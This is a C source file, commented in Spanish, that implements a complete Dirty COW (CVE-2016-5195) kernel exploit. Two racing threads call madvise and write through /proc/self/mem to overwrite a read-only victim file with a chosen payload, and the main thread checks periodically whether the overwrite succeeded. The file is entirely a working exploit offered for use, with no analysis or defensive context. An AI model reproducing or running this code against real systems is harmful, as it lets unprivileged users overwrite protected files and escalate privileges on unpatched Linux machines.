/*
 * dirtycow3.c - CVE-2016-5195 version canonica: dos hilos en bucle cerrado,
 * millones de intentos, verificacion periodica desde el hilo principal.
 * Uso: ./dirtycow3 <victima> <payload> [segundos]
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <unistd.h>

#define PAGESZ 4096

static volatile int parar = 0;
static char *mapa;
static size_t mapa_len;
static char *payload;
static size_t plen;
static int mfd;

static void *hilo_madvise(void *arg)
{
    (void)arg;
    while (!parar)
        madvise(mapa, mapa_len, MADV_DONTNEED);
    return NULL;
}

static void *hilo_escribe(void *arg)
{
    (void)arg;
    while (!parar) {
        if (lseek(mfd, (off_t)mapa, SEEK_SET) == (off_t)-1)
            continue;
        write(mfd, payload, plen);
    }
    return NULL;
}

static int coincide(const char *ruta)
{
    int fd = open(ruta, O_RDONLY);
    if (fd < 0)
        return 0;
    char buf[65536];
    ssize_t n = read(fd, buf, plen);
    close(fd);
    return n == (ssize_t)plen && memcmp(buf, payload, plen) == 0;
}

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "uso: %s <victima> <payload> [segundos]\n", argv[0]);
        return 2;
    }
    int limite = (argc > 3) ? atoi(argv[3]) : 120;

    int vfd = open(argv[1], O_RDONLY);
    if (vfd < 0) { perror("open victima"); return 2; }
    struct stat st;
    if (fstat(vfd, &st) != 0) { perror("fstat"); return 2; }

    int pfd = open(argv[2], O_RDONLY);
    if (pfd < 0) { perror("open payload"); return 2; }
    payload = malloc(65536);
    plen = read(pfd, payload, 65536);
    close(pfd);
    if (plen <= 0) { perror("read payload"); return 2; }
    if (plen > (size_t)st.st_size) {
        fprintf(stderr, "error: payload %ld > archivo %ld\n", (long)plen, (long)st.st_size);
        return 2;
    }
    if (coincide(argv[1])) { printf("YA ESTABA\n"); return 0; }

    mapa_len = (size_t)(((plen + PAGESZ - 1) / PAGESZ) * PAGESZ);
    mapa = mmap(NULL, mapa_len, PROT_READ, MAP_PRIVATE, vfd, 0);
    if (mapa == MAP_FAILED) { perror("mmap"); return 2; }

    mfd = open("/proc/self/mem", O_RDWR);
    if (mfd < 0) { perror("open /proc/self/mem"); return 2; }

    pthread_t t1, t2;
    pthread_create(&t1, NULL, hilo_madvise, NULL);
    pthread_create(&t2, NULL, hilo_escribe, NULL);

    int ok = 0, s;
    for (s = 1; s <= limite; s++) {
        sleep(1);
        if (coincide(argv[1])) { ok = 1; break; }
        if (s % 10 == 0)
            fprintf(stderr, "  ... %d s de %d\n", s, limite);
    }
    parar = 1;
    pthread_join(t1, NULL);
    pthread_join(t2, NULL);

    if (ok) { printf("ESCRITO Y VERIFICADO a los %d s: %s\n", s, argv[1]); return 0; }
    printf("FALLO tras %d s de carrera\n", limite);
    return 1;
}
